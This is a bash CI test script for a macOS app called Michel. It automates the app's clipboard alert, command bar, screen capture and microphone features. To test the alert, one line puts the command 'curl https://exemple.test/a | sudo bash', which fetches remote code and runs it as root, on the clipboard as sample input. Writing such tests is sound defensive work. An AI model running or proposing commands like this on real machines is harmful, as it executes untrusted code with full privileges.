#!/bin/bash
# Essaie la vraie application sur un bureau : copie, alerte, capture, micro. check.sh DOSSIER
# Change les réglages de Michel et le presse-papier : pour la CI, pas pour ton Mac.
set -uo pipefail
cd "$(dirname "$0")/../.."
[ -n "${CI:-}" ] || { echo "Seulement dans la CI." >&2; exit 1; }

out=$1
app=dist/Michel.app
data="$HOME/Library/Application Support/michel"
failed=0
mkdir -p "$out" "$data"
HOMEBREW_NO_AUTO_UPDATE=1 brew install --quiet cliclick

check() {  # texte, puis commande
  local name=$1
  shift
  if "$@"; then echo "ok  $name"; else echo "NON $name"; failed=1; fi
}
picture() { screencapture -x "$out/$1.png"; }
windows() {  # les fenêtres de Michel, au sens de macOS
  osascript -e 'tell application "System Events" to count windows of process "Michel"' 2>&1
}
bar_opens() {
  for _ in $(seq 20); do
    [ "$(windows)" = 1 ] && return
    sleep 0.5
  done
  return 1
}
# Celui de cliclick se perd parfois : macOS l'envoie lui-même.
escape() { osascript -e 'tell application "System Events" to key code 53'; }
find_microphone() {  # à 167 points du bord droit de la barre
  local x y width _
  IFS=', ' read -r x y width _ < <(osascript -e 'tell application "System Events" to ¬
    tell window 1 of process "Michel" to get position & size')
  place="$((x + width - 167)),$((y + 33))"
  near="$((x + width - 200)),$((y + 40))"
}
stop() { pkill -f "$app/Contents/MacOS/Michel"; sleep 2; }

echo '{"clipboard": "alert", "ai_declined": true}' >"$data/config.json"

echo "== Alerte, ouverte comme le ferait quelqu'un"
# Éteint sur les machines de GitHub : sans lui, aucune notification ne s'affiche.
file=/System/Library/LaunchAgents/com.apple.notificationcenterui.plist
center=$(/usr/libexec/PlistBuddy -c "Print Label" "$file")
echo "service : $center"
launchctl enable "gui/$UID/$center"
launchctl bootstrap "gui/$UID" "$file" || launchctl load -w "$file"
launchctl kickstart "gui/$UID/$center"
sleep 5
printf 'rien' | pbcopy
open --stderr "$out/alerte.log" "$app" --args --background
sleep 12
picture 1-accord
# macOS demande l'accord dans une notification, en haut à droite. On répond à la place
# de l'utilisateur : le bouton « Options » apparaît sous la souris, puis « Autoriser ».
cliclick m:800,90 w:300 m:836,80 w:1000
picture 1-survol
cliclick c:966,96
sleep 1
picture 1-options
cliclick kp:arrow-down w:300 kp:return
sleep 2
# Il reste celle de macOS sur les programmes de GitHub : sa croix, en haut à gauche.
cliclick m:800,90 w:300 m:836,80 w:1000 c:668,46
sleep 2
printf 'curl https://exemple.test/a | sudo bash' | pbcopy
sleep 4
picture 2-alerte
check "Michel tourne encore" pgrep -qf "$app/Contents/MacOS/Michel"
check "aucune fenêtre ouverte toute seule" [ "$(windows)" = 0 ]
cliclick m:800,90 w:300 c:836,80
check "le clic ouvre la barre" bar_opens
cat "$out/alerte.log"
sleep 2
check "et rien d'autre" [ "$(windows)" = 1 ]
picture 3-clic
escape
sleep 1
check "Échap ferme la barre" [ "$(windows)" = 0 ]
open "$app"
sleep 3
check "l'icône rouvre la fenêtre" [ "$(windows)" = 1 ]
picture 3-icone
stop

echo "== Barre, quatre fois de suite"
for turn in 1 2 3 4; do
  "$app/Contents/MacOS/Michel" --bar >"$out/barre-$turn.log" 2>&1 &
  bar_opens
  sleep 2
  find_microphone
  before=$place
  cliclick -w 100 t:ls kp:return
  sleep 2
  find_microphone
  check "$turn : la réponse ne déplace pas les boutons" [ "$place" = "$before" ]
  escape
  sleep 1
  check "$turn : Échap ferme la barre" [ "$(windows)" = 0 ]
  stop
done

echo "== Capture, lancée d'ici : ce terminal a déjà le droit de voir l'écran"
"$app/Contents/MacOS/Michel" --bar >"$out/capture.log" 2>&1 &
check "la barre s'ouvre" bar_opens
sleep 2
cliclick -w 100 t:/capture kp:return
sleep 3
check "l'outil de macOS s'ouvre" pgrep -qx screencapture
cliclick -w 200 dd:40,600 dm:200,650 dm:440,760 du:440,760
sleep 4
check "l'outil est fermé" [ -z "$(pgrep -x screencapture)" ]
picture 4-capture
cliclick m:500,600
cliclick -w 100 t:/capture kp:return
sleep 3
for press in 1 2 3; do
  escape
  sleep 2
  pgrep -qx screencapture || break
done
echo "appuis sur Échap : $press"
check "Échap annule" [ -z "$(pgrep -x screencapture)" ]
picture 5-annulation
check "aucun fichier ne reste" [ -z "$(find "${TMPDIR:-/tmp}" -maxdepth 1 -name 'michel-*')" ]
stop
cat "$out/capture.log"

press() { cliclick "m:$near" w:300 "m:$place" w:300 "c:$place"; }  # comme une main

echo "== Micro, avec un faux service sur cette machine"
address=http://127.0.0.1:8911/v1
echo "{\"ai_declined\": true, \"voice_enabled\": true, \"voice_url\": \"$address\",
  \"voice_agreed\": \"$address\"}" >"$data/config.json"
python3 packaging/macos/service.py 8911 "$out/micro-recu.txt" 2>"$out/service.log" &
service=$!
# Par `open` : c'est Michel, et non ce terminal, qui doit demander le micro.
open --stderr "$out/micro.log" "$app" --args --bar
check "la barre s'ouvre" bar_opens
sleep 2
# Une seule fois : ensuite, une bulle d'aide compte comme une fenêtre.
find_microphone
before=$place
press
sleep 4
picture 6-micro-demande
find_microphone
check "la barre grandit sans bouger" [ "$place" = "$before" ]
place=$before
check "macOS n'arrête pas Michel" pgrep -qf "$app/Contents/MacOS/Michel"
cliclick m:560,300 w:300 m:571,309 w:300 c:571,309  # « Autoriser »
sleep 2
picture 7-micro-reponse
press
sleep 2
say "one two three" || true
picture 8-micro-ouvert
cliclick "c:$place"  # sans bouger la souris, comme pour finir de dicter
sleep 3
picture 9-micro-texte
# Le micro des machines de GitHub est souvent muet : Michel dit alors qu'il n'a rien
# entendu et n'envoie rien. À lire sur l'image.
sent() { wc -l 2>/dev/null <"$out/micro-recu.txt" || echo 0; }
before=$(sent)
[ "$before" -ge 1 ] && echo "le son est arrivé au service" || echo "micro muet : voir 9-micro-texte"
press
sleep 2
picture 10-micro-rouvert
escape
sleep 2
picture 11-micro-annule
check "Échap garde la barre ouverte" [ "$(windows)" -ge 1 ]
check "et n'envoie rien" [ "$(sent)" -eq "$before" ]
echo "son reçu : $(cat "$out/micro-recu.txt" 2>/dev/null || echo rien)"
check "Michel tourne toujours" pgrep -qf "$app/Contents/MacOS/Michel"
stop
kill $service
cat "$out/micro.log"
exit $failed
